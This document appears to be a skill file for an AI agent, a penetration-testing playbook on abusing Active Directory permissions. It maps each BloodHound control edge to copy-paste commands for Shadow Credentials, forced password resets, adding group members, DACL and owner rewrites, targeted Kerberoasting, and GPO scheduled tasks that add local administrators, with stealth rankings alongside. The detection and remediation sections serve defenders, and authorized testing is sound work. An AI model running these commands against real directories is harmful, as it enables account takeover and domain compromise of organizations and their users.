---
name: godmode-ad-acl-abuse
description: "Active Directory DACL/ACE abuse for authorized engagements: turn dangerous object permissions into account takeover. Covers GenericAll, GenericWrite, WriteDACL, WriteOwner, Owns, AddMember/WriteSPN, ForceChangePassword, AllExtendedRights, and Shadow Credentials (writing msDS-KeyCredentialLink with Whisker/pyWhisker/Certipy shadow). Includes BloodHound edge-to-exploit mapping, abuse via PowerView/PowerSploit, Impacket (dacledit, owneredit, addcomputer, rbcd), bloodyAD, net rpc, targeted Kerberoast/AS-REP chains, GPO and OU ACL abuse, and cleanup/OPSEC. Load when BloodHound shows an outbound control edge from an account you own to a user, group, computer, GPO, or OU."
version: "1.2.0"
last_verified: "2026-12-25"
category: active-directory
surface: "On-prem Active Directory (DACLs)"
severity: high
difficulty: advanced
triggers:
  - "acl abuse active directory"
  - "genericall genericwrite"
  - "writedacl writeowner"
  - "shadow credentials"
  - "msds-keycredentiallink"
  - "forcechangepassword"
  - "dacledit owneredit"
  - "bloodhound edge exploit"
  - "addmember abuse"
tags:
  - active-directory
  - acl
  - privilege-escalation
  - shadow-credentials
  - dacl
mitre:
  - T1222.001
  - T1098
  - T1484.001
  - T1649
  - T1078.002
cwe:
  - CWE-284
  - CWE-269
tools:
  - powerview
  - impacket-dacledit
  - bloodyAD
  - whisker
  - certipy
prerequisites:
  - godmode-rules-of-engagement
  - godmode-ad-recon
related:
  - godmode-kerberoasting
  - godmode-asreproasting
  - godmode-delegation-abuse
  - godmode-adcs-abuse
  - godmode-ad-persistence
authorization: required
sources:
  - title: "harmj0y — Abusing Active Directory Permissions with PowerView"
    url: "https://blog.harmj0y.net/redteaming/abusing-active-directory-permissions-with-powerview/"
    kind: research
  - title: "Elad Shamir — Shadow Credentials: Abusing Key Trust Account Mapping"
    url: "https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab"
    date: "2021-06"
    kind: research
  - title: "The Hacker Recipes — DACL abuse"
    url: "https://www.thehacker.recipes/ad/movement/dacl"
    kind: research
  - title: "Whisker — msDS-KeyCredentialLink manipulation"
    url: "https://github.com/eladshamir/Whisker"
    kind: tool
  - title: "pyWhisker — cross-platform Shadow Credentials"
    url: "https://github.com/ShutdownRepo/pywhisker"
    kind: tool
  - title: "bloodyAD — AD privilege escalation framework"
    url: "https://github.com/CravateRouge/bloodyAD"
    kind: tool
  - title: "Impacket dacledit.py / owneredit.py"
    url: "https://github.com/fortra/impacket/blob/master/examples/dacledit.py"
    kind: tool
  - title: "BloodHound CE — Edges / abuse reference"
    url: "https://bloodhound.specterops.io/resources/edges/overview"
    kind: docs
  - title: "BloodHound CE — ReadGMSAPassword edge"
    url: "https://bloodhound.specterops.io/resources/edges/read-gmsa-password"
    kind: docs
  - title: "Impacket addcomputer.py (argument parser: -delete, -no-add, -method)"
    url: "https://github.com/fortra/impacket/blob/master/examples/addcomputer.py"
    kind: tool
---

# Active Directory ACL / DACL Abuse

Every AD object has a DACL — a list of ACEs granting principals rights over it. Misconfigured ACEs are the connective tissue of almost every BloodHound attack path: a helpdesk group with `ForceChangePassword` over executives, a service account with `GenericWrite` over a server, an OU with `WriteDACL` for "Authenticated Users." Each dangerous right is a concrete takeover primitive. This skill maps every common BloodHound control edge to the exact command that abuses it — and the cleanup to undo it.

> **Authorization:** These techniques *change the directory* (reset passwords, add group members, rewrite DACLs/owners, add key credentials). Each is reversible but production-affecting. Only act within written scope, change the minimum needed to prove impact, and **restore every modification**. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Collect the graph** (`godmode-ad-recon`), mark Owned, find outbound control edges to higher-value nodes.
2. **Identify the right** on the target object (GenericAll, GenericWrite, WriteDACL, WriteOwner, AddMember, ForceChangePassword, AllExtendedRights, WriteProperty on specific attrs).
3. **Pick the lowest-impact abuse** that proves control — Shadow Credentials (no password reset) over ForceChangePassword where possible.
4. **Execute**, capture evidence, **mark newly owned**, and re-path.
5. **Restore** the object (remove added ACE/member/keycredential, revert owner/UAC/SPN).
6. **Chain** to the next edge until you reach the objective.

---

## Edge → Abuse Decision Table

| BloodHound edge / right | On a **user** | On a **group** | On a **computer** | On **domain/OU/GPO** |
|---|---|---|---|---|
| **GenericAll** | Shadow Creds → or ForceChangePassword → or targeted (AS-REP/Kerberoast) | AddMember | Shadow Creds → PKINIT/RBCD; or RBCD | GPO abuse / add ACE / createChild |
| **GenericWrite** | Shadow Creds; targeted Kerberoast (write SPN); targeted AS-REP (write UAC); set `logonScript` | AddMember (write `member`) | Shadow Creds; RBCD (write `msDS-AllowedToActOnBehalfOf…`) | edit GPO / link |
| **WriteDACL** | grant yourself GenericAll (dacledit) → then as above | grant self AddMember | grant self control | DCSync rights at domain root (→ `godmode-dcsync-dcshadow`) |
| **WriteOwner / Owns** | set self owner → WriteDACL → control | set self owner → control | set self owner → control | own the object → full control |
| **ForceChangePassword / User-Force-Change-Password** | reset the user's password | — | — | — |
| **AddMember / WriteProperty(member)** | — | add yourself to the group | — | — |
| **AllExtendedRights** | ForceChangePassword | — | read legacy LAPS `ms-Mcs-AdmPwd` (confidential attr) | DCSync (if DS-Replication rights) |
| **ReadGMSAPassword** (listed in `msDS-GroupMSAMembership`) | — | — | read gMSA `msDS-ManagedPassword` → NT hash of the gMSA | — |
| **AddKeyCredentialLink** | Shadow Credentials | — | Shadow Credentials | — |

**Preference order for user takeover:** Shadow Credentials (stealthiest, no password change, user keeps working) → targeted Kerberoast/AS-REP (offline crack, recover the *real* password) → ForceChangePassword (noisiest, locks the real user out of their password). Choose by OPSEC and whether you need the plaintext.

---

## Shadow Credentials (the modern default)

If you can write **`msDS-KeyCredentialLink`** on a target (granted by GenericAll, GenericWrite, or AddKeyCredentialLink), add your own public key as a Key Credential, then authenticate as the target via **PKINIT** (Kerberos with certificates) and recover its NT hash — **without touching its password**. Requires the domain to have AD CS / at least one DC with a KDC cert (PKINIT), and `StrongCertificateBindingEnforcement` does not block this since you authenticate *as* the account with a valid key.

```powershell
# Whisker (Windows): add a KeyCredential, get a cert, auto-run Rubeus to PKINIT + get NT hash
Whisker.exe add /target:victim$ 
#  -> prints a Rubeus asktgt command with the embedded cert; run it:
Rubeus.exe asktgt /user:victim$ /certificate:<b64> /password:<pfxpw> /getcredentials /nowrap
# Clean up
Whisker.exe remove /target:victim$ /deviceid:<guid>
```

```bash
# pyWhisker (Linux): add the key credential
pywhisker -d domain.local -u attacker -p pass --target victim --action add --filename shadow
# Then PKINIT with the generated cert to get a TGT + NT hash
gettgtpkinit.py -cert-pfx shadow.pfx -pfx-pass '<pw>' domain.local/victim victim.ccache
export KRB5CCNAME=victim.ccache
getnthash.py -key <AS-REP-key-from-gettgtpkinit> domain.local/victim
# Or in one shot with Certipy:
certipy shadow auto -u attacker@domain.local -p pass -account victim -dc-ip DC_IP
# Cleanup
pywhisker -d domain.local -u attacker -p pass --target victim --action remove --device-id <guid>
```

`certipy shadow auto` does add-key → PKINIT → recover NT hash → remove-key in one command, and is the fastest path. **Always remove the key credential** afterward — a lingering attacker key on a Tier 0 account is persistence you did not clean up (and is detectable).

---

## Password-Reset & Group Abuse

### ForceChangePassword (reset a user's password)

```bash
# Impacket (Kerberos or NTLM) — set a new password you control
net rpc password victim 'NewP@ssw0rd!' -U 'domain.local/attacker%pass' -S DC_IP
# bloodyAD
bloodyAD -u attacker -p pass -d domain.local --host DC_IP set password victim 'NewP@ssw0rd!'
# PowerView (Windows)
$cred = ConvertTo-SecureString 'NewP@ssw0rd!' -AsPlainText -Force
Set-DomainUserPassword -Identity victim -AccountPassword $cred
```

This **locks the real user out of their password** (loud, disruptive). Prefer Shadow Credentials. If you must reset, note the original is now unknown — record it and coordinate restoration with the client.

### AddMember (add yourself to a group)

```bash
net rpc group addmem "Target Group" attacker -U 'domain.local/attacker%pass' -S DC_IP
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add groupMember "Target Group" attacker
# PowerView
Add-DomainGroupMember -Identity 'Target Group' -Members attacker
# Cleanup
net rpc group delmem "Target Group" attacker -U 'domain.local/attacker%pass' -S DC_IP
```

Chained membership matters: if "Target Group" is nested into a privileged group, you inherit that. Remove yourself when done.

---

## Rewriting DACLs & Ownership

### WriteDACL → grant yourself rights

```bash
# Impacket dacledit: give attacker GenericAll (or FullControl) over the target
dacledit.py -action write -rights FullControl -principal attacker -target-dn 'CN=victim,...' \
  'domain.local/attacker:pass' -dc-ip DC_IP
# bloodyAD equivalent
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add genericAll 'CN=victim,...' attacker
# Read current DACL first (for restore) and remove after
dacledit.py -action read -target-dn 'CN=victim,...' 'domain.local/attacker:pass' -dc-ip DC_IP
dacledit.py -action remove -rights FullControl -principal attacker -target-dn 'CN=victim,...' ...
```

### WriteOwner / Owns → take ownership, then WriteDACL

```bash
# Impacket owneredit: set attacker as owner (owner can always edit the DACL)
owneredit.py -action write -new-owner attacker -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
# Then grant yourself control:
dacledit.py -action write -rights FullControl -principal attacker -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
# Restore the original owner afterward
owneredit.py -action write -new-owner <original> -target victim ...
```

**WriteDACL at the domain root** (or DS-Replication extended rights) → grant yourself DCSync rights → dump all hashes. See `godmode-dcsync-dcshadow`.

---

## Chaining ACLs into Kerberos Roasting

A write primitive over a *user* becomes an offline password crack:

```powershell
# Targeted Kerberoast: write a temporary SPN, roast, remove SPN  (GenericWrite/GenericAll)
Set-DomainObject -Identity victim -Set @{serviceprincipalname='fake/x'}
Rubeus.exe kerberoast /user:victim /nowrap
Set-DomainObject -Identity victim -Clear serviceprincipalname
# Targeted AS-REP: flip DONT_REQ_PREAUTH, roast, restore
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}
Rubeus.exe asreproast /user:victim /format:hashcat /nowrap
Set-DomainObject -Identity victim -XOR @{useraccountcontrol=4194304}
```

```bash
# Impacket: iterate every writable account and targeted-Kerberoast each
targetedKerberoast.py -v -d domain.local -u attacker -p pass
```

See `godmode-kerberoasting` / `godmode-asreproasting` for the cracking step. This recovers the account's *real* password (useful for other services) rather than resetting it.

---

## GPO & OU ACL Abuse (control of many hosts)

Write access to a **GPO** (edit) or an **OU** (link a GPO / create child objects / WriteDACL) pushes configuration to every computer/user in scope — a one-to-many takeover.

```bash
# bloodyAD: who/what a GPO applies to, and link abuse via SharpGPOAbuse (Windows)
# SharpGPOAbuse (Windows): add a scheduled task / local admin via an editable GPO
SharpGPOAbuse.exe --AddComputerTask --TaskName "u" --Author x --Command cmd.exe \
  --Arguments "/c net localgroup administrators attacker /add" --GPOName "Vuln GPO"
```

OU `GenericAll`/`WriteDACL` → you can set a DACL on the OU that *inherits* to child objects, or `createChild` a computer and use it (RBCD). GPO abuse is high-blast-radius — scope it tightly and clean up the GPO/task. See `godmode-ad-persistence` for durable GPO footholds (authorized only).

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2021-06+ | **Shadow Credentials** (write `msDS-KeyCredentialLink`) → PKINIT → NT hash, no password reset | Domains with PKINIT/AD CS | Elad Shamir; `certipy shadow auto`, Whisker/pyWhisker — the preferred modern abuse |
| ongoing | **Targeted Kerberoast/AS-REP** from any user-write edge | Writable user objects | recovers real password offline |
| ongoing | **dacledit/owneredit/bloodyAD** cross-platform DACL rewriting from Linux | Any object you can WriteDACL/WriteOwner | no Windows host needed |
| 2022+ | **RBCD from GenericWrite on a computer** (write `msDS-AllowedToActOnBehalfOfOtherIdentity`) | Computer objects | → `godmode-delegation-abuse` |
| 2025-05 | **BadSuccessor (CVE-2025-53779)** — `CreateChild`/write over an OU to spawn a **dMSA** linked to a target (`msDS-ManagedAccountPrecededByLink`), inheriting its keys; a write primitive over an OU/dMSA becomes account takeover | Windows Server 2025 dMSA (patched Aug 2025, residual scenarios) | Akamai (Yuval Gordon); verify patch state — `godmode-delegation-abuse` covers the dMSA chain |
| ongoing | **`certipy shadow auto`** one-command Shadow Credentials (add key → PKINIT → NT hash → remove) | Domains with PKINIT/AD CS | fastest stealth user takeover from a write edge |
| ongoing | **GPO abuse from writable GPO/OU** (`pyGPOAbuse`/SharpGPOAbuse) — one-to-many host takeover | Editable GPOs linked to many hosts | high blast radius; scope tightly and clean up |

Shadow Credentials is a design-level abuse of Key Trust mapping, not a single CVE — it works wherever the prerequisites exist. BadSuccessor is a genuine CVE (CVE-2025-53779); verify the target's patch level before relying on the pre-patch behavior.

---

## Command Arsenal

The commands above cover the common edges. The **full, copy-paste command arsenal** — every BloodHound control edge mapped to exact Windows (PowerView/Whisker/Rubeus/SharpGPOAbuse) and Linux (Impacket dacledit/owneredit/addcomputer/rbcd, bloodyAD, pyWhisker, Certipy, net rpc, pyGPOAbuse) tooling, plus read-before-write capture for clean restore, GUID references for extended rights, and per-object (user/group/computer/GPO/OU) recipes — is in [`arsenal.md`](arsenal.md). Load it when you have a specific edge to abuse.

## Bypass Playbook / OPSEC

DACL abuse *changes the directory* — the OPSEC game is choosing the least-detectable primitive and restoring exactly. The full playbook — the Shadow-Creds-vs-roast-vs-reset stealth ranking, read-before-write / restore discipline, inheritance-blast-radius control, honeytoken-object awareness, PKINIT prerequisite checks, and tying each abuse to its 5136/4662/4728/4724/4738 observable — is in [`bypasses.md`](bypasses.md).

---

## Proving Impact (Safe PoC)

- Demonstrate control with the **least disruptive** primitive: Shadow Credentials (recover NT hash, immediately remove the key) proves full takeover without changing the user's password.
- For group edges, add yourself, screenshot effective membership/access, then **remove yourself**.
- Record the exact ACE/edge abused (principal, right, target DN) — that line is the remediation ticket.
- Never leave added ACEs, group memberships, key credentials, SPNs, or UAC changes in place.

## Detection / Defender View

- **Directory object modification — Event 5136** (and 4662 for property access) is the backbone. Hunt for:
  - Writes to **`msDS-KeyCredentialLink`** on users/computers — rare and high-fidelity; a non-ADCS/non-device-registration process adding a key credential to a privileged account is almost always Shadow Credentials.
  - **DACL/owner changes** on privileged objects (ACE added granting control; owner changed) — 5136 with `nTSecurityDescriptor` modifications; Event **4670** (permissions on an object changed).
  - **Group membership changes — 4728/4732/4756** (member added to global/local/universal group), especially to privileged groups.
  - **Password resets — 4724** (admin reset) and **4723** (self change) on sensitive accounts.
  - **UAC / SPN flips — 4738/5136** toggling `DONT_REQ_PREAUTH` or adding/removing `servicePrincipalName` (targeted roasting).
- **Honeytokens:** a decoy privileged-looking user/group with tight 5136/4728 alerting; a decoy with a planted `msDS-KeyCredentialLink` monitor.
- **BloodHound for defense:** blue teams run the same graph to find and remove the dangerous ACEs before you can.

## Remediation

- **Audit and prune ACLs** on Tier 0 objects: remove non-admin GenericAll/GenericWrite/WriteDACL/WriteOwner/AddMember and extended rights. Use BloodHound/`Find-InterestingDomainAcl` to find them.
- **Protect `msDS-KeyCredentialLink`:** restrict who can write it; deploy and monitor it; where Windows Hello for Business isn't used, alert on any write. Enforce strong certificate mapping.
- **Tiered administration** so helpdesk/service accounts can't control executive/admin objects.
- **Protected Users** + "sensitive, cannot be delegated" for Tier 0; least-privilege delegated OU admin.
- **Alert on 5136/4662/4728/4724/4738** for privileged objects; baseline who legitimately changes DACLs.

## Engagement Cheatsheet

```bash
# 1. From BloodHound: Owned -> control edge -> target. Identify the right.
# 2. Stealth user takeover (no password change):
certipy shadow auto -u attacker@domain.local -p pass -account victim -dc-ip DC_IP   # -> NT hash
# 3. Group edge:
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add groupMember 'Priv Group' attacker
# 4. WriteDACL/WriteOwner -> grant self control (read DACL first for restore):
owneredit.py -action write -new-owner attacker -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
dacledit.py  -action write -rights FullControl -principal attacker -target victim 'domain.local/attacker:pass' -dc-ip DC_IP
# 5. Recover real password instead of resetting:
targetedKerberoast.py -d domain.local -u attacker -p pass
# 6. RESTORE every change (remove key cred / member / ACE / owner / SPN / UAC). Re-path in BloodHound.
```

## Pitfalls & OPSEC

- **ForceChangePassword is destructive** — it locks the real user out of their password and is loud (4724). Prefer Shadow Credentials or roasting.
- **Clean up everything.** Lingering key credentials, ACEs, group memberships, SPNs, and UAC flips are both detections and accidental persistence you're responsible for.
- **Read before you write** DACLs/owners — capture the original so you can restore exactly.
- **Shadow Credentials needs PKINIT** (a KDC cert / AD CS). If PKINIT is absent it fails — fall back to roasting or password reset.
- **Inheritance surprises** — writing an ACE on an OU/container can cascade to many children; scope it and verify what you actually changed.
- **Time skew** breaks the PKINIT/Kerberos steps — sync to the DC.

## Key References

- ATT&CK: T1222.001 (Windows file/dir permissions mod), T1098 (account manipulation), T1484.001 (GPO modification), T1649 (forge/steal auth certificates — Shadow Creds path), T1078.002.
- harmj0y — Abusing AD Permissions with PowerView — https://blog.harmj0y.net/redteaming/abusing-active-directory-permissions-with-powerview/
- Elad Shamir — Shadow Credentials — https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab
- The Hacker Recipes — DACL abuse — https://www.thehacker.recipes/ad/movement/dacl
- Whisker — https://github.com/eladshamir/Whisker ; pyWhisker — https://github.com/ShutdownRepo/pywhisker
- bloodyAD — https://github.com/CravateRouge/bloodyAD ; Impacket dacledit/owneredit — https://github.com/fortra/impacket
- BloodHound CE edges — https://bloodhound.specterops.io/resources/edges/overview ; ReadGMSAPassword — https://bloodhound.specterops.io/resources/edges/read-gmsa-password
- Impacket addcomputer.py (`-delete` removes a machine account) — https://github.com/fortra/impacket/blob/master/examples/addcomputer.py
